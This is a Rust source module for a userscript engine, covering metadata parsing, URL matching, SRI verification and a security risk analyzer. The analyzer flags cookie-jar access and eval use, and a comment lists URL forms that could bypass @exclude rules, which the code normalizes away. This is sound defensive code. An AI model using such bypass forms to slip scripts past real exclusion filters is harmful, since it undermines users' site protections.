//! Native Userscript Engine (`==UserScript==` Metadata Parser, Chromium Match Pattern
//! & Glob Engine, SRI Integrity Verifier, Security Risk Analyzer, Isolated-World `GM_*`
//! / `GM.*` Wrapper Generator, and Tampermonkey/Violentmonkey JSON+ZIP Backup Manager).
//!
//! 100% pure Rust, zero external runtime dependencies.

use crate::{starts_with_ascii_ci, unix_now};
use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256, Sha384, Sha512};
use std::borrow::Cow;
use std::cell::OnceCell;
use std::collections::{BTreeMap, BTreeSet, HashMap, VecDeque};
use std::fs;
use std::io::{Cursor, Read, Write};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};

/// Maximum single userscript size accepted on import (4 MiB).
pub const MAX_USERSCRIPT_BYTES: usize = 4 * 1024 * 1024;
/// Maximum number of entries allowed per userscript in `kv_storage`.
pub const MAX_KV_KEYS_PER_SCRIPT: usize = 512;
/// Maximum cumulative key+value bytes allowed per userscript in `kv_storage` (4 MiB).
pub const MAX_KV_TOTAL_BYTES_PER_SCRIPT: usize = 4 * 1024 * 1024;
const INDEX_SAVE_DEBOUNCE: std::time::Duration = std::time::Duration::from_millis(250);

/// Maximum number of entries accepted from a userscript ZIP backup.
const MAX_ZIP_IMPORT_ENTRIES: usize = 256;
/// Maximum cumulative decompressed bytes accepted from a userscript ZIP backup (16 MiB).
const MAX_ZIP_IMPORT_TOTAL_BYTES: usize = 16 * 1024 * 1024;

// ============================================================================
// 1. Metadata Types & `==UserScript==` Block Parser
// ============================================================================

/// Execution timing corresponding to `@run-at`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
#[derive(Default)]
pub enum RunAt {
    DocumentStart,
    DocumentBody,
    #[default]
    DocumentEnd,
    DocumentIdle,
    ContextMenu,
}


impl RunAt {
    pub fn parse(raw: &str) -> Self {
        match raw.trim().to_ascii_lowercase().as_str() {
            "document-start" => Self::DocumentStart,
            "document-body" => Self::DocumentBody,
            "document-end" => Self::DocumentEnd,
            "document-idle" => Self::DocumentIdle,
            "context-menu" => Self::ContextMenu,
            _ => Self::DocumentEnd,
        }
    }

    pub fn as_str(&self) -> &'static str {
        match self {
            Self::DocumentStart => "document-start",
            Self::DocumentBody => "document-body",
            Self::DocumentEnd => "document-end",
            Self::DocumentIdle => "document-idle",
            Self::ContextMenu => "context-menu",
        }
    }
}

/// Complete parsed metadata from a `// ==UserScript== ... // ==/UserScript==` header.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct UserScriptMeta {
    pub name: String,
    #[serde(default)]
    pub localized_names: BTreeMap<String, String>,
    pub namespace: Option<String>,
    pub version: Option<String>,
    pub description: Option<String>,
    #[serde(default)]
    pub localized_descriptions: BTreeMap<String, String>,
    pub author: Option<String>,
    pub icon: Option<String>,
    #[serde(default)]
    pub matches: Vec<String>,
    #[serde(default)]
    pub includes: Vec<String>,
    #[serde(default)]
    pub excludes: Vec<String>,
    #[serde(default)]
    pub exclude_matches: Vec<String>,
    #[serde(default)]
    pub grants: Vec<String>,
    #[serde(default)]
    pub requires: Vec<String>,
    #[serde(default)]
    pub resources: BTreeMap<String, String>,
    pub run_at: RunAt,
    #[serde(default)]
    pub connects: Vec<String>,
    #[serde(default)]
    pub noframes: bool,
    pub update_url: Option<String>,
    pub download_url: Option<String>,
    pub homepage_url: Option<String>,
    /// Raw metadata header block preserved verbatim for `GM_info.scriptMetaStr`.
    #[serde(default)]
    pub raw_meta_block: String,
}

fn lookup_localized<'a>(map: &'a BTreeMap<String, String>, lang: &str) -> Option<&'a str> {
    let lower = lang.trim().to_ascii_lowercase();
    map.get(&lower)
        .or_else(|| lower.split(['-', '_']).next().and_then(|b| map.get(b)))
        .map(String::as_str)
}

impl UserScriptMeta {
    /// Returns `@name:<lang>` (or base language prefix) if available, otherwise `@name`.
    pub fn display_name(&self, lang: &str) -> &str {
        lookup_localized(&self.localized_names, lang).unwrap_or(self.name.as_str())
    }

    /// Returns `@description:<lang>` if available, otherwise `@description`.
    pub fn display_description(&self, lang: &str) -> Option<&str> {
        lookup_localized(&self.localized_descriptions, lang).or(self.description.as_deref())
    }

    /// Checks whether a specific `GM_*` or `GM.*` API was requested via `@grant`.
    pub fn has_grant(&self, grant_name: &str) -> bool {
        self.grants.iter().any(|g| g == grant_name)
    }

    /// Deterministic stable script ID derived from `@namespace` + `@name` (SHA-256 prefix).
    pub fn compute_id(&self) -> String {
        let mut hasher = Sha256::new();
        hasher.update(self.namespace.as_deref().unwrap_or("singularity:default").as_bytes());
        hasher.update(b"\0");
        hasher.update(self.name.as_bytes());
        let digest = hasher.finalize();
        hex::encode(&digest[..16])
    }
}

/// Parses a `==UserScript==` metadata block from userscript JavaScript source.
pub fn parse_userscript_metadata(source: &str) -> Result<UserScriptMeta, String> {
    if source.len() > MAX_USERSCRIPT_BYTES {
        return Err(format!(
            "Userscript exceeds maximum size of {} bytes",
            MAX_USERSCRIPT_BYTES
        ));
    }

    let mut in_block = false;
    let mut found_end = false;
    let mut meta = UserScriptMeta::default();

    for raw_line in source.lines() {
        let line = raw_line.trim_end_matches('\r');
        let trimmed = line.trim();

        if !in_block {
            if trimmed
                .strip_prefix("//")
                .is_some_and(|rest| rest.trim() == "==UserScript==")
            {
                in_block = true;
                meta.raw_meta_block.push_str(line);
            }
            continue;
        }

        meta.raw_meta_block.push('\n');
        meta.raw_meta_block.push_str(line);
        let Some(comment_body) = trimmed.strip_prefix("//") else {
            continue;
        };
        let body = comment_body.trim();
        if body == "==/UserScript==" {
            found_end = true;
            break;
        }
        let Some(directive) = body.strip_prefix('@') else {
            continue;
        };

        let (key, val) = match directive.find(|c: char| c.is_whitespace()) {
            Some(idx) => (directive[..idx].trim(), directive[idx..].trim()),
            None => (directive.trim(), ""),
        };

        if let Some(locale) = key.strip_prefix("name:") {
            let loc = locale.trim().to_ascii_lowercase();
            if !loc.is_empty() && !val.is_empty() {
                meta.localized_names.insert(loc, val.to_string());
            }
            continue;
        }
        if let Some(locale) = key.strip_prefix("description:") {
            let loc = locale.trim().to_ascii_lowercase();
            if !loc.is_empty() && !val.is_empty() {
                meta.localized_descriptions.insert(loc, val.to_string());
            }
            continue;
        }

        match key {
            "name" if meta.name.is_empty() && !val.is_empty() => meta.name = val.to_string(),
            "namespace" if !val.is_empty() => meta.namespace = Some(val.to_string()),
            "version" if !val.is_empty() => meta.version = Some(val.to_string()),
            "description" if meta.description.is_none() && !val.is_empty() => {
                meta.description = Some(val.to_string());
            }
            "author" if !val.is_empty() => meta.author = Some(val.to_string()),
            "icon" | "iconURL" | "icon64" | "icon64URL"
                if meta.icon.is_none() && !val.is_empty() =>
            {
                meta.icon = Some(val.to_string());
            }
            "match" if !val.is_empty() => meta.matches.push(val.to_string()),
            "include" if !val.is_empty() => meta.includes.push(val.to_string()),
            "exclude" if !val.is_empty() => meta.excludes.push(val.to_string()),
            "exclude-match" if !val.is_empty() => meta.exclude_matches.push(val.to_string()),
            "grant" if !val.is_empty() && !meta.grants.iter().any(|g| g == val) => {
                meta.grants.push(val.to_string());
            }
            "require" if !val.is_empty() => meta.requires.push(val.to_string()),
            "resource" => {
                let mut parts = val.split_whitespace();
                if let (Some(res_name), Some(res_url)) = (parts.next(), parts.next()) {
                    meta.resources
                        .insert(res_name.to_string(), res_url.to_string());
                }
            }
            "run-at" => meta.run_at = RunAt::parse(val),
            "connect" if !val.is_empty() && !meta.connects.iter().any(|c| c == val) => {
                meta.connects.push(val.to_string());
            }
            "noframes" => meta.noframes = true,
            "updateURL" if !val.is_empty() => meta.update_url = Some(val.to_string()),
            "downloadURL" if !val.is_empty() => meta.download_url = Some(val.to_string()),
            "homepageURL" | "homepage" | "website" | "source"
                if meta.homepage_url.is_none() && !val.is_empty() =>
            {
                meta.homepage_url = Some(val.to_string());
            }
            _ => {}
        }
    }

    if !in_block || !found_end {
        return Err("Missing complete // ==UserScript== ... // ==/UserScript== header block".into());
    }
    if meta.name.trim().is_empty() {
        return Err("Userscript metadata is missing required @name directive".into());
    }
    if meta.grants.is_empty() {
        meta.grants.push("none".into());
    }
    Ok(meta)
}

// ============================================================================
// 2. URL Matching Engine (Chromium Match Patterns + Wildcard Globs + Excludes)
// ============================================================================

#[derive(Debug, Clone)]
struct ParsedUrlParts<'a> {
    scheme: &'a str,
    host: &'a str,
    path_and_query: Cow<'a, str>,
}

fn extract_bracketed_or_plain_host(host_port: &str, allow_wildcard_port: bool) -> Option<&str> {
    if host_port.starts_with('[') {
        // IPv6 literal [::1]:8080 — reject unclosed bracket or non-port trailing garbage
        let end = host_port.find(']')?;
        let after = &host_port[end + 1..];
        if !after.is_empty()
            && !after.strip_prefix(':').is_some_and(|p| {
                (allow_wildcard_port && p == "*")
                    || (!p.is_empty()
                        && p.bytes().all(|b| b.is_ascii_digit())
                        && p.parse::<u16>().is_ok_and(|n| n > 0))
            })
        {
            return None;
        }
        Some(&host_port[..=end])
    } else {
        let raw_host = match host_port.split_once(':') {
            Some((h, p)) => {
                let port_ok = (allow_wildcard_port && p == "*")
                    || (!p.is_empty()
                        && p.bytes().all(|b| b.is_ascii_digit())
                        && p.parse::<u16>().is_ok_and(|n| n > 0));
                if !port_ok {
                    return None;
                }
                h
            }
            None => host_port,
        };
        let trimmed = raw_host.trim_end_matches('.');
        (!trimmed.is_empty()).then_some(trimmed)
    }
}

fn split_url_parts(url: &str) -> Option<ParsedUrlParts<'_>> {
    let sep = url.find("://")?;
    let scheme = &url[..sep];
    if scheme.is_empty() {
        return None;
    }
    let after_scheme = &url[sep + 3..];
    if scheme.eq_ignore_ascii_case("file") {
        return Some(ParsedUrlParts {
            scheme,
            host: "",
            path_and_query: Cow::Borrowed(after_scheme),
        });
    }
    let authority_end = after_scheme
        .find(['/', '?', '#', '\\'])
        .unwrap_or(after_scheme.len());
    let authority = &after_scheme[..authority_end];
    let rest = &after_scheme[authority_end..];
    let path_and_query = if rest.is_empty() || rest.starts_with('#') {
        Cow::Borrowed("/")
    } else if rest.contains('\\') {
        let normalized = rest.replace('\\', "/");
        if normalized.starts_with('/') {
            Cow::Owned(normalized)
        } else {
            Cow::Owned(format!("/{}", normalized))
        }
    } else if rest.starts_with('/') {
        Cow::Borrowed(rest)
    } else if rest.starts_with('?') {
        Cow::Owned(format!("/{}", rest))
    } else {
        Cow::Borrowed("/")
    };
    // Strip userinfo@ and :port from host
    let host_port = authority.rsplit('@').next().unwrap_or(authority);
    let host = extract_bracketed_or_plain_host(host_port, false)?;
    Some(ParsedUrlParts {
        scheme,
        host,
        path_and_query,
    })
}

#[inline]
fn ends_with_ascii_ci(s: &str, suffix: &str) -> bool {
    let Some(start) = s.len().checked_sub(suffix.len()) else {
        return false;
    };
    s.is_char_boundary(start) && s[start..].eq_ignore_ascii_case(suffix)
}

#[inline]
fn host_matches_wildcard_base(u_host: &str, base: &str) -> bool {
    if base.is_empty() {
        return false;
    }
    if u_host.eq_ignore_ascii_case(base) {
        return true;
    }
    let Some(dot_idx) = base
        .len()
        .checked_add(1)
        .and_then(|need| u_host.len().checked_sub(need))
    else {
        return false;
    };
    u_host.as_bytes()[dot_idx] == b'.'
        && u_host.is_char_boundary(dot_idx + 1)
        && u_host[dot_idx + 1..].eq_ignore_ascii_case(base)
}

fn match_chromium_pattern_parts(pattern: &str, u: &ParsedUrlParts<'_>) -> bool {
    let pat = pattern.trim();
    if pat.is_empty() {
        return false;
    }

    if pat == "<all_urls>" {
        return ["http", "https", "file", "ftp", "ws", "wss"]
            .iter()
            .any(|s| u.scheme.eq_ignore_ascii_case(s));
    }

    let Some(sep) = pat.find("://") else {
        return false;
    };
    let p_scheme = &pat[..sep];
    let rest = &pat[sep + 3..];

    // Scheme check: `*` matches http and https only per Chromium spec
    let scheme_ok = if p_scheme == "*" {
        u.scheme.eq_ignore_ascii_case("http") || u.scheme.eq_ignore_ascii_case("https")
    } else {
        p_scheme.eq_ignore_ascii_case(u.scheme)
    };
    if !scheme_ok {
        return false;
    }

    if p_scheme.eq_ignore_ascii_case("file") {
        return glob_match(rest, u.path_and_query.as_ref());
    }

    let Some(slash_idx) = rest.find('/') else {
        return false;
    };
    let Some(p_host) = extract_bracketed_or_plain_host(&rest[..slash_idx], true) else {
        return false;
    };
    let p_path = &rest[slash_idx..];

    let host_ok = if p_host == "*" {
        !u.host.is_empty()
    } else if let Some(base) = p_host.strip_prefix("*.") {
        host_matches_wildcard_base(u.host, base)
    } else {
        u.host.eq_ignore_ascii_case(p_host)
    };
    if !host_ok {
        return false;
    }

    // Strip fragment from URL before path matching
    let url_path_no_hash = u
        .path_and_query
        .as_ref()
        .split('#')
        .next()
        .unwrap_or(u.path_and_query.as_ref());
    glob_match(p_path, url_path_no_hash)
}

/// Evaluates a Chromium match pattern such as `*://*.example.com/*`, `<all_urls>`,
/// `https://example.com/docs/*`, or `file:///home/*`.
pub fn match_chromium_pattern(pattern: &str, url: &str) -> bool {
    let pat = pattern.trim();
    !pat.is_empty()
        && split_url_parts(url).is_some_and(|u| match_chromium_pattern_parts(pat, &u))
}

#[inline]
fn push_ascii_lowercased(out: &mut String, s: &str) {
    for ch in s.chars() {
        out.push(ch.to_ascii_lowercase());
    }
}

fn split_host_and_numeric_port(raw_host_port: &str) -> (&str, Option<u16>, bool) {
    if raw_host_port.starts_with('[') {
        if let Some(end) = raw_host_port.find(']') {
            let h = &raw_host_port[..=end];
            let after = &raw_host_port[end + 1..];
            if after.is_empty() {
                return (h, None, false);
            }
            if let Some(p_s) = after.strip_prefix(':') {
                if !p_s.is_empty() && p_s.bytes().all(|b| b.is_ascii_digit()) {
                    if let Ok(p) = p_s.parse::<u16>() {
                        if p > 0 {
                            return (h, Some(p), true);
                        }
                    }
                }
            }
        }
        (raw_host_port, None, false)
    } else if let Some((h, p_s)) = raw_host_port.rsplit_once(':') {
        if !h.contains(':') && !p_s.is_empty() && p_s.bytes().all(|b| b.is_ascii_digit()) {
            if let Ok(p) = p_s.parse::<u16>() {
                if p > 0 {
                    return (h, Some(p), true);
                }
            }
        }
        (raw_host_port, None, false)
    } else {
        (raw_host_port, None, false)
    }
}

fn normalize_url_scheme_host(input: &str, normalize_rest: bool) -> Cow<'_, str> {
    let Some(sep) = input.find("://") else {
        return Cow::Borrowed(input);
    };
    let scheme = &input[..sep];
    let after_scheme = &input[sep + 3..];
    let authority_end = after_scheme
        .find(['/', '?', '#', '\\'])
        .unwrap_or(after_scheme.len());
    let authority = &after_scheme[..authority_end];
    let rest = &after_scheme[authority_end..];

    let (userinfo_prefix, raw_host_port) = match authority.rfind('@') {
        Some(at_idx) => (&authority[..=at_idx], &authority[at_idx + 1..]),
        None => ("", authority),
    };

    // For live URLs (`normalize_rest == true`), strip userinfo, trailing FQDN dots, and
    // default scheme ports (`:443`/`:0443` for https, `:80`/`:080` for http) while normalizing
    // non-default numeric ports so `@exclude https://bank.example/*` cannot be bypassed by
    // `https://x@bank.example/...`, `https://bank.example.:0443/...`, `https://bank.example`,
    // or `https://bank.example#frag`.
    let effective_userinfo = if normalize_rest { "" } else { userinfo_prefix };
    let (raw_host, parsed_port, had_numeric_port) = if normalize_rest {
        split_host_and_numeric_port(raw_host_port)
    } else {
        (raw_host_port, None, false)
    };
    let norm_host = if normalize_rest && !raw_host.starts_with('[') {
        raw_host.trim_end_matches('.')
    } else {
        raw_host
    };
    let default_port = if scheme.eq_ignore_ascii_case("https") {
        Some(443)
    } else if scheme.eq_ignore_ascii_case("http") {
        Some(80)
    } else {
        None
    };
    let emit_port = if normalize_rest && had_numeric_port && parsed_port != default_port {
        parsed_port
    } else {
        None
    };

    let stripped_authority_part = effective_userinfo.len() != userinfo_prefix.len()
        || norm_host.len() != raw_host_port.len()
        || had_numeric_port;
    let needs_lower = scheme.bytes().any(|b| b.is_ascii_uppercase())
        || norm_host.bytes().any(|b| b.is_ascii_uppercase());
    let needs_rest_norm = normalize_rest
        && (rest.is_empty()
            || rest.starts_with('?')
            || rest.starts_with('#')
            || rest.contains('\\'));
    if !stripped_authority_part && !needs_lower && !needs_rest_norm {
        return Cow::Borrowed(input);
    }

    let mut out = String::with_capacity(input.len() + usize::from(needs_rest_norm));
    push_ascii_lowercased(&mut out, scheme);
    out.push_str("://");
    out.push_str(effective_userinfo);
    push_ascii_lowercased(&mut out, norm_host);
    if let Some(port) = emit_port {
        use std::fmt::Write as _;
        let _ = write!(out, ":{port}");
    }
    if needs_rest_norm && rest.contains('\\') {
        if !rest.starts_with('/') && !rest.starts_with('\\') {
            out.push('/');
        }
        for ch in rest.chars() {
            out.push(if ch == '\\' { '/' } else { ch });
        }
    } else if needs_rest_norm && (rest.is_empty() || rest.starts_with('?') || rest.starts_with('#'))
    {
        out.push('/');
        out.push_str(rest);
    } else {
        out.push_str(rest);
    }
    Cow::Owned(out)
}

fn match_glob_normalized(pattern: &str, norm_url: &str) -> bool {
    let pat = pattern.trim();
    if pat.is_empty() {
        return false;
    }
    if pat == "*" || pat == "<all_urls>" {
        return true;
    }
    let norm_pat = normalize_url_scheme_host(pat, false);
    // Support Greasemonkey `.tld/` magic TLD by expanding to `.*` without allocating if absent
    if norm_pat.contains(".tld/") || norm_pat.contains(".tld:") {
        let expanded = norm_pat.replace(".tld/", ".*/").replace(".tld:", ".*:");
        glob_match(&expanded, norm_url)
    } else {
        glob_match(&norm_pat, norm_url)
    }
}

/// Evaluates a `@include` / `@exclude` wildcard glob pattern (supports `*` and `.tld`).
pub fn match_glob_url(pattern: &str, url: &str) -> bool {
    let pat = pattern.trim();
    if pat.is_empty() {
        return false;
    }
    if pat == "*" || pat == "<all_urls>" {
        return true;
    }
    let norm_url = normalize_url_scheme_host(url, true);
    match_glob_normalized(pat, &norm_url)
}

/// Strictly linear-time `O(|pattern| + |text|)`, zero-allocation wildcard (`*`) glob matcher
/// backed by Rust's Two-Way `str::find`. Immune to backtracking DoS and handles literal `*`
/// characters in `text` without breaking wildcard expansion.
fn glob_match(pattern: &str, text: &str) -> bool {
    let mut parts = pattern.split('*');
    let first = parts.next().unwrap_or("");
    let Some(last) = parts.next_back() else {
        return text == first;
    };
    let Some(rest) = text.strip_prefix(first) else {
        return false;
    };
    let Some(mut middle) = rest.strip_suffix(last) else {
        return false;
    };
    for seg in parts {
        if seg.is_empty() {
            continue;
        }
        let Some(idx) = middle.find(seg) else {
            return false;
        };
        middle = &middle[idx + seg.len()..];
    }
    true
}

fn is_loopback_or_local_host(raw_host: &str) -> bool {
    // Keep documentation prefix `2001:db8::/32` allowed for existing `@match` IPv6 tests,
    // while blocking all RFC1918, CGNAT, link-local/metadata, ULA, site-local, NAT64,
    // IPv4-compatible, IPv4-mapped non-global, Teredo, 6to4 non-global, loopback, and unspecified IPs.
    crate::is_non_global_host(raw_host, false)
}

/// Pre-validated and pre-split public `http://` or `https://` URL so
/// [`UserscriptManager::scripts_for_url`] parses, validates, and normalizes the URL once
/// instead of repeating the work for every installed userscript and pattern.
struct PreparedWebUrl<'a> {
    trimmed: &'a str,
    parts: ParsedUrlParts<'a>,
    norm_glob: OnceCell<Cow<'a, str>>,
}

impl<'a> PreparedWebUrl<'a> {
    fn parse(url: &'a str) -> Option<Self> {
        // Strict allow-list: only public http:// and https:// URLs without control characters are eligible.
        let trimmed = url.trim();
        if trimmed.bytes().any(|b| b < 0x20 || b == 0x7f)
            || (!trimmed.is_ascii() && trimmed.chars().any(|c| c.is_control()))
        {
            return None;
        }
        if !(starts_with_ascii_ci(trimmed, "https://") || starts_with_ascii_ci(trimmed, "http://"))
        {
            return None;
        }
        let parts = split_url_parts(trimmed)?;
        if parts.host.is_empty() || is_loopback_or_local_host(parts.host) {
            return None;
        }
        Some(Self {
            trimmed,
            parts,
            norm_glob: OnceCell::new(),
        })
    }

    #[inline]
    fn glob_url(&self) -> &str {
        self.norm_glob
            .get_or_init(|| normalize_url_scheme_host(self.trimmed, true))
            .as_ref()
    }

    fn matches_meta(&self, meta: &UserScriptMeta, is_main_frame: bool) -> bool {
        if meta.noframes && !is_main_frame {
            return false;
        }
        // Exclusions take absolute precedence
        if meta
            .exclude_matches
            .iter()
            .any(|ex| match_chromium_pattern_parts(ex, &self.parts))
        {
            return false;
        }
        if !meta.excludes.is_empty() {
            let norm_url = self.glob_url();
            if meta.excludes.iter().any(|ex| match_glob_normalized(ex, norm_url)) {
                return false;
            }
        }

        // Must satisfy at least one @match or @include rule
        if meta
            .matches
            .iter()
            .any(|m| match_chromium_pattern_parts(m, &self.parts))
        {
            return true;
        }
        if !meta.includes.is_empty() {
            let norm_url = self.glob_url();
            return meta
                .includes
                .iter()
                .any(|inc| match_glob_normalized(inc, norm_url));
        }
        false
    }
}

/// Determines whether a userscript should run on `url` (respecting `@noframes`,
/// `@exclude`, `@exclude-match`, `@match`, and `@include`).
pub fn matches_url(meta: &UserScriptMeta, url: &str, is_main_frame: bool) -> bool {
    if meta.noframes && !is_main_frame {
        return false;
    }
    PreparedWebUrl::parse(url).is_some_and(|prepared| prepared.matches_meta(meta, is_main_frame))
}

// ============================================================================
// 3. Subresource Integrity (SRI) Verifier for `@require` / `@resource`
// ============================================================================

/// Verifies downloaded bytes against a Userscript SRI hash fragment (`#sha256=<hex|b64>`,
/// `#sha384=...`, `#sha512=...`, or HTML SRI `sha256-<b64>`).
///
/// Accepts either a full `@require` URL containing `#sha256=...` or a bare SRI spec.
/// Returns `Ok(true)` when the digest matches in constant time, `Ok(false)` on mismatch,
/// or `Err` when the spec is missing/unsupported/malformed.
pub fn verify_sri_hash(bytes: &[u8], sri_spec: &str) -> Result<bool, String> {
    let spec_part = match sri_spec.find('#') {
        Some(idx) => &sri_spec[idx + 1..],
        None => sri_spec.trim(),
    };
    if spec_part.is_empty() {
        return Err("Missing SRI hash specification".into());
    }

    // Support comma/semicolon-separated Tampermonkey fragments (e.g. `#sha256=abc,md5=xyz`)
    // and standard HTML SRI tokens (`sha256-<base64=>`) without misparsing Base64 `=` padding.
    let mut evaluated_any = false;
    for token in spec_part.split([',', ';', ' ']).filter(|s| !s.is_empty()) {
        let Some((alg, encoded)) = extract_sri_alg_and_digest(token) else {
            continue;
        };

        let mut computed_buf = [0u8; 64];
        let digest_len = match alg {
            "sha256" => {
                computed_buf[..32].copy_from_slice(&Sha256::digest(bytes));
                32
            }
            "sha384" => {
                computed_buf[..48].copy_from_slice(&Sha384::digest(bytes));
                48
            }
            "sha512" => {
                computed_buf[..64].copy_from_slice(&Sha512::digest(bytes));
                64
            }
            _ => continue,
        };

        let expected = decode_digest_bytes(encoded, digest_len)
            .ok_or_else(|| format!("Invalid {} digest encoding '{}'", alg, encoded))?;

        evaluated_any = true;
        if !ct_eq(&computed_buf[..digest_len], &expected) {
            return Ok(false);
        }
    }

    if !evaluated_any {
        return Err(format!(
            "No supported SHA-256/384/512 SRI hash found in '{}'",
            sri_spec
        ));
    }
    Ok(true)
}

fn extract_sri_alg_and_digest(token: &str) -> Option<(&'static str, &str)> {
    const PREFIXES: &[(&str, &str)] = &[
        ("sha256=", "sha256"),
        ("sha-256=", "sha256"),
        ("sha256-", "sha256"),
        ("sha384=", "sha384"),
        ("sha-384=", "sha384"),
        ("sha384-", "sha384"),
        ("sha512=", "sha512"),
        ("sha-512=", "sha512"),
        ("sha512-", "sha512"),
    ];
    let trimmed = token.trim();
    for &(prefix, canonical_alg) in PREFIXES {
        if trimmed.len() >= prefix.len()
            && trimmed.as_bytes()[..prefix.len()].eq_ignore_ascii_case(prefix.as_bytes())
        {
            return Some((canonical_alg, trimmed[prefix.len()..].trim()));
        }
    }
    None
}

fn has_valid_sri_pin(require_url: &str) -> bool {
    let Some(idx) = require_url.find('#') else {
        return false;
    };
    let spec_part = require_url[idx + 1..].trim();
    if spec_part.is_empty() {
        return false;
    }
    let mut found_valid = false;
    for token in spec_part.split([',', ';', ' ']).filter(|s| !s.is_empty()) {
        let Some((alg, encoded)) = extract_sri_alg_and_digest(token) else {
            continue;
        };
        let digest_len = match alg {
            "sha256" => 32,
            "sha384" => 48,
            "sha512" => 64,
            _ => continue,
        };
        if decode_digest_bytes(encoded, digest_len).is_none() {
            return false;
        }
        found_valid = true;
    }
    found_valid
}

fn decode_digest_bytes(encoded: &str, expected_len: usize) -> Option<Vec<u8>> {
    if encoded.len() == expected_len * 2 && encoded.bytes().all(|b| b.is_ascii_hexdigit()) {
        return hex::decode(encoded).ok();
    }
    let decoded = BASE64.decode(encoded).ok()?;
    (decoded.len() == expected_len).then_some(decoded)
}

fn ct_eq(a: &[u8], b: &[u8]) -> bool {
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0u8;
    for (&x, &y) in a.iter().zip(b.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

// ============================================================================
// 4. Security Risk Badge Analyzer
// ============================================================================

/// Risk severity shown in the Userscript Manager UI before enabling/installing a script.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum RiskSeverity {
    Low,
    Medium,
    High,
    Critical,
}

/// Security risk badge surfaced to the user for a userscript.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptRiskBadge {
    pub code: String,
    pub severity: RiskSeverity,
    pub title_en: String,
    pub title_fr: String,
    pub detail: String,
}

/// Inspects parsed metadata and source code to produce actionable security risk badges.
pub fn analyze_script_risks(meta: &UserScriptMeta, source: &str) -> Vec<ScriptRiskBadge> {
    let mut badges = Vec::new();
    let mut push_badge =
        |code: &str, severity: RiskSeverity, title_en: &str, title_fr: &str, detail: String| {
            badges.push(ScriptRiskBadge {
                code: code.into(),
                severity,
                title_en: title_en.into(),
                title_fr: title_fr.into(),
                detail,
            });
        };

    if meta.has_grant("GM_xmlhttpRequest") || meta.has_grant("GM.xmlHttpRequest") {
        let wildcard_connect = meta.connects.is_empty() || meta.connects.iter().any(|c| c == "*");
        push_badge(
            if wildcard_connect { "gm_xhr_wildcard" } else { "gm_xhr" },
            if wildcard_connect { RiskSeverity::Critical } else { RiskSeverity::High },
            "Cross-Origin Network Requests",
            "Requêtes réseau inter-origines",
            if wildcard_connect {
                "Script requests GM_xmlhttpRequest with unrestricted @connect * access.".into()
            } else {
                format!(
                    "Script can send cross-origin requests to: {}",
                    meta.connects.join(", ")
                )
            },
        );
    }

    if meta.has_grant("unsafeWindow") {
        push_badge(
            "unsafe_window",
            RiskSeverity::High,
            "Direct Page Context Access (unsafeWindow)",
            "Accès direct au contexte de la page (unsafeWindow)",
            "Bypasses isolated-world boundary and shares JavaScript objects with the host webpage.".into(),
        );
    }

    if meta.has_grant("GM_cookie") || meta.has_grant("GM.cookie") {
        push_badge(
            "gm_cookie",
            RiskSeverity::Critical,
            "Cookie Jar Access (GM_cookie)",
            "Accès aux cookies (GM_cookie)",
            "Can read or modify authentication cookies on matched sites.".into(),
        );
    }

    if meta.has_grant("GM_download") || meta.has_grant("GM.download") {
        push_badge(
            "gm_download",
            RiskSeverity::High,
            "File Download Capability (GM_download)",
            "Téléchargement de fichiers (GM_download)",
            "Can trigger background downloads directly to disk.".into(),
        );
    }

    if meta.has_grant("GM_setClipboard") || meta.has_grant("GM.setClipboard") {
        push_badge(
            "gm_clipboard",
            RiskSeverity::Medium,
            "Clipboard Write Access",
            "Accès en écriture au presse-papiers",
            "Can overwrite the system clipboard contents.".into(),
        );
    }

    let broad_scope = meta
        .matches
        .iter()
        .chain(meta.includes.iter())
        .any(|p| matches!(p.as_str(), "<all_urls>" | "*://*/*" | "*" | "http*://*/*"));
    if broad_scope {
        push_badge(
            "broad_match_all_sites",
            RiskSeverity::Medium,
            "Runs on All Websites",
            "Exécuté sur tous les sites web",
            "Script matches every website instead of specific domains.".into(),
        );
    }

    let unverified_count = meta
        .requires
        .iter()
        .filter(|r| !has_valid_sri_pin(r))
        .count();
    if unverified_count > 0 {
        push_badge(
            "unverified_require",
            RiskSeverity::Medium,
            "External @require Without SRI Hash",
            "Dépendance @require sans empreinte SRI",
            format!(
                "{} external @require script(s) lack a #sha256/#sha384/#sha512 integrity pin.",
                unverified_count
            ),
        );
    }

    if source.contains("eval(") || source.contains("new Function(") {
        push_badge(
            "dynamic_code_eval",
            RiskSeverity::High,
            "Dynamic Code Execution (eval / Function)",
            "Exécution dynamique de code (eval / Function)",
            "Script body invokes eval() or new Function().".into(),
        );
    }

    badges.sort_by(|a, b| b.severity.cmp(&a.severity).then_with(|| a.code.cmp(&b.code)));
    badges
}

// ============================================================================
// 5. Isolated-World JS Wrapper Generator (`GM_*` / `GM.*`)
// ============================================================================

fn escape_json_for_js_embed(json: &str) -> Cow<'_, str> {
    let bytes = json.as_bytes();
    let mut out: Option<String> = None;
    let mut last = 0usize;
    let mut i = 0usize;
    while i < bytes.len() {
        let replacement: Option<(&str, usize)> = match bytes[i] {
            b'<' => Some(("\\u003C", 1)),
            b'>' => Some(("\\u003E", 1)),
            b'&' => Some(("\\u0026", 1)),
            // UTF-8 encodings of U+2028 (E2 80 A8) and U+2029 (E2 80 A9)
            0xE2 if i + 2 < bytes.len() && bytes[i + 1] == 0x80 => match bytes[i + 2] {
                0xA8 => Some(("\\u2028", 3)),
                0xA9 => Some(("\\u2029", 3)),
                _ => None,
            },
            _ => None,
        };
        if let Some((esc, skip)) = replacement {
            let buf = out.get_or_insert_with(|| String::with_capacity(json.len() + 32));
            buf.push_str(&json[last..i]);
            buf.push_str(esc);
            i += skip;
            last = i;
        } else {
            i += 1;
        }
    }
    match out {
        Some(mut buf) => {
            buf.push_str(&json[last..]);
            Cow::Owned(buf)
        }
        None => Cow::Borrowed(json),
    }
}

